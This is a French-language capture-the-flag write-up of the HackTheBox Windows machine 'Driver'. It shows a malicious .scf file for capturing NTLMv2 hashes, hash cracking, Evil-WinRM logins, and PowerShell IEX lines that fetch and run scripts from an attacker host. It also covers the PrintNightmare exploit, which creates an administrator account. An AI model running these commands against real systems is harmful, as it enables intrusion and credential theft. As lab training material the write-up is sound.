---
description: >-
  Driver HackTheBox Easy Windows machine writeup covering Password Guessing, SCF Malicious File, and Print Spooler Local privilege escalation (PrintNightmare) [CVE-2021-1675], with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Driver HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/387" %}

{% hint style="warning" %}
**Skills:**

* Password Guessing
* SCF Malicious File
* Print Spooler Local Privilege Escalation (PrintNightmare) \[CVE-2021-1675]
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2354).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2355).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :** Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap :

```bash
nmap --open -sS -n -Pn --min-rate 5000 -vvv 10.10.10.106 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2356).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractport :**

Utilisation de la fonction extractport pour afficher de manière synthétique les ports ouverts et les copier dans le presse-papiers.

<figure><img src="../../../.gitbook/assets/image (2357).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap :** Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80,135,445 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2358).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP:

<figure><img src="../../../.gitbook/assets/image (2360).png" alt="" width="563"><figcaption></figcaption></figure>

### Analyse du port 80 :

Le port 80 héberge un serveur web avec un panneau de connexion.

<figure><img src="../../../.gitbook/assets/image (2359).png" alt=""><figcaption></figcaption></figure>

En analysant avec **WhatWeb**, on identifie un nom d’utilisateur par défaut : `admin`.

<figure><img src="../../../.gitbook/assets/image (2361).png" alt=""><figcaption></figcaption></figure>

Tentative de connexion avec `admin:admin` comme identifiant.

### MFP Firmware Upadate center:

<figure><img src="../../../.gitbook/assets/image (2362).png" alt=""><figcaption></figcaption></figure>

Le site propose une option de téléchargement de firmware. Le message indique :

> Sélectionnez le modèle d'imprimante et téléchargez la mise à jour du firmware correspondante sur notre partage de fichiers. Notre équipe de test examinera les téléchargements manuellement et commencera les tests prochainement.

<figure><img src="../../../.gitbook/assets/image (2363).png" alt=""><figcaption></figcaption></figure>

## Exploitation - SCF Malicious File :

Création d'un fichier malveillant `.scf` pour capturer le NTLMv2 d’un utilisateur lorsqu’il l’ouvre :

```
[Shell]
Command=2
IconFile=\\10.10.14.7\smbFolder\pentestlab.ico
[Taskbar]
Command=ToggleDesktop
```

Mise en écoute avec **impacket** pour capturer le NTLMv2 :

```bash
impacket-smbserver smbFolder $(pwd) -smb2support
```

Capture du hash NTLMv2 de l'utilisateur `tony`.

<figure><img src="../../../.gitbook/assets/image (2366).png" alt=""><figcaption></figcaption></figure>

Craquage du hash NTLM avec **John** :

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

`tony:liltony`

<figure><img src="../../../.gitbook/assets/image (2367).png" alt=""><figcaption></figcaption></figure>

## Connexion SMB et WinRM:

**Vérification des accès** avec CrackMapExec :

```bash
crackmapexec smb 10.10.10.106 -u 'tony' -p 'liltony'
```

<figure><img src="../../../.gitbook/assets/image (2368).png" alt=""><figcaption></figcaption></figure>

**Connexion WinRM** avec CrackMapExec :

```bash
crackmapexec winrm 10.10.11.106 -u 'tony' -p 'liltony'
```

<figure><img src="../../../.gitbook/assets/image (2369).png" alt=""><figcaption></figcaption></figure>

**Prise de contrôle avec Evil-WinRM** :

```bash
evil-winrm -i 10.10.11.106 -u 'tony' -p 'liltony'
```

<figure><img src="../../../.gitbook/assets/{83DBB4B7-3735-441E-BAEC-536EB7A44ACD}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt:

<figure><img src="../../../.gitbook/assets/{83DBB4B7-3735-441E-BAEC-536EB7A44ACD}.png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation :

### **1. Énumération avec PowerUp :**

* Téléchargement du script **PowerUp.ps1** sur la machine d’attaque et ajout de la commande `Invoke-AllChecks` à la fin pour lancer toutes les vérifications.

{% embed url="https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/refs/heads/dev/Privesc/PowerUp.ps1" %}

Transfert du script vers la machine victime via un serveur HTTP Python :

```bash
python3 -m http.server 80
```

Exécution sur la machine cible :

```powershell
IEX(New-Object Net.WebClient).downloadString('http://10.10.14.7/PowerUp.ps1')
```

> **Résultat** : Aucun élément pertinent trouvé.

<figure><img src="../../../.gitbook/assets/image (1179).png" alt=""><figcaption></figcaption></figure>

### **2. Énumération avec winPEAS :**

{% embed url="https://github.com/peass-ng/PEASS-ng/releases/tag/20241101-6f46e855" %}

Transfert de l’outil **winPEASx64.exe** vers la machine victime :

`upload winPEASx64.exe`

<figure><img src="../../../.gitbook/assets/image (1180).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1181).png" alt=""><figcaption></figcaption></figure>

## **Exploitation de PrintNightmare \[CVE-2021-1675] :**

Un processus **spoolsv** vulnérable est détecté, écoutant sur un port TCP.

<figure><img src="../../../.gitbook/assets/image (1182).png" alt=""><figcaption></figcaption></figure>

Utilisation d'un script d'exploit pour PrintNightmare, disponible sur GitHub.

{% embed url="https://github.com/calebstewart/CVE-2021-1675" %}

<figure><img src="../../../.gitbook/assets/image (1184).png" alt=""><figcaption></figcaption></figure>

voila les commandes a executter

1. **Transfert du script** pour éviter le blocage par Windows Defender :

```powershell
IEX(New-Object Net.WebClient).downloadString('http://10.10.14.7/CVE-2021-1675.ps1')
```

2. **Création d’un utilisateur administrateur** nommé `jordan` :

```powershell
Invoke-Nightmare -DriverName "Xerox" -NewUser "jordan" -NewPassword "jordan1234!$" 
```

<figure><img src="../../../.gitbook/assets/image (1185).png" alt=""><figcaption></figcaption></figure>

`jordan:jordan1234!$`

> **Statut** : L’utilisateur `jordan` est désormais dans le groupe administrateurs.

<figure><img src="../../../.gitbook/assets/image (1187).png" alt=""><figcaption></figcaption></figure>

### Connexion avec les Privilèges Administrateurs

Connexion à la machine via WinRM avec **Evil-WinRM** :

```powershell
evil-winrm -i 10.10.11.106 -u 'jordan' -p 'jordan1234!$'
```

<figure><img src="../../../.gitbook/assets/image (1186).png" alt=""><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (1188).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{4038B3C8-9E7D-4907-9CE6-B5E611D5FA88}.png" alt="" width="521"><figcaption></figcaption></figure>
